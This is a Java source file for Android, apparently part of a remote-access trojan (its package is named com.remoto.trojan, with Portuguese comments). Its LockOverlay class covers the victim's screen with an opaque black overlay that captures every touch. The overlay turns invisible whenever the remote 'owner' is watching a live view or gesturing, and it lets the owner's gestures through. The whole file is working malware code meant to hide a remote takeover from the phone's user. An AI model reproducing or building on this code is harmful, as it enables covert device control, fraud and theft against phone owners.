package com.remoto.trojan;

import android.content.Context;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.FrameLayout;

/** Ecrã de bloqueio: tela preta que cobre o ecrã e apanha todos os toques da pessoa. */
public class LockOverlay {
    public static volatile boolean locked = false;
    private static volatile boolean ownerLive = false;
    private static volatile long flashUntil = 0;
    private static View view = null;
    private static WindowManager wm = null;
    private static WindowManager.LayoutParams lp = null;

    public static boolean isLocked() {
        return locked;
    }

    private static void applyAlpha() {
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                if (view == null) return;
                boolean hidden = ownerLive || System.currentTimeMillis() < flashUntil;
                float a = hidden ? 0f : 1f;
                try { view.setAlpha(a); } catch (Throwable t) {}
                if (wm != null && lp != null) {
                    try {
                        lp.alpha = a;
                        wm.updateViewLayout(view, lp);
                    } catch (Throwable t) {}
                }
            }
        });
    }

    /** Enquanto o dono ve o Live, a tela preta fica invisivel. */
    public static void setOwnerLive(final boolean on) {
        ownerLive = on;
        applyAlpha();
    }

    /** Esconde a tela preta por um momento (gesto do dono). */
    public static void flashHidden(long ms) {
        flashUntil = System.currentTimeMillis() + ms;
        applyAlpha();
        new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
            public void run() { applyAlpha(); }
        }, ms + 40);
    }

    public static boolean show(final Context ctx) {
        if (view != null) {
            locked = true;
            applyAlpha();
            return true;
        }
        final Object mon = new Object();
        Handler h = new Handler(Looper.getMainLooper());
        h.post(new Runnable() {
            public void run() {
                try {
                    wm = (WindowManager) ctx.getSystemService(Context.WINDOW_SERVICE);
                    FrameLayout root = new FrameLayout(ctx);
                    root.setBackgroundColor(0xFF000000);
                    root.setOnTouchListener(new View.OnTouchListener() {
                        public boolean onTouch(View v, MotionEvent e) {
                            return true;
                        }
                    });
                    lp = new WindowManager.LayoutParams(
                            WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT,
                            Build.VERSION.SDK_INT >= 26 ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                                    : WindowManager.LayoutParams.TYPE_PHONE,
                            WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                                    | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
                                    | WindowManager.LayoutParams.FLAG_FULLSCREEN
                                    | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                            PixelFormat.TRANSLUCENT);
                    lp.gravity = Gravity.TOP | Gravity.LEFT;
                    boolean hidden = ownerLive || System.currentTimeMillis() < flashUntil;
                    lp.alpha = hidden ? 0f : 1f;
                    root.setAlpha(hidden ? 0f : 1f);
                    wm.addView(root, lp);
                    view = root;
                    locked = true;
                } catch (Throwable t) {
                    view = null;
                }
                synchronized (mon) {
                    mon.notifyAll();
                }
            }
        });
        synchronized (mon) {
            if (view == null) {
                try {
                    mon.wait(1500);
                } catch (Exception e) {
                }
            }
        }
        locked = (view != null);
        return locked;
    }

    /** Deixa os gestos do dono passar por baixo do ecrã de bloqueio. */
    public static void setTouchable(final boolean touchable) {
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                if (view == null || wm == null || lp == null) return;
                if (touchable) lp.flags &= ~WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE;
                else lp.flags |= WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE;
                try {
                    wm.updateViewLayout(view, lp);
                } catch (Throwable t) {
                }
            }
        });
    }

    public static void hide(final Context ctx) {
        locked = false;
        ownerLive = false;
        flashUntil = 0;
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try {
                    if (view != null && wm != null) wm.removeView(view);
                } catch (Throwable t) {
                }
                view = null;
            }
        });
    }
}
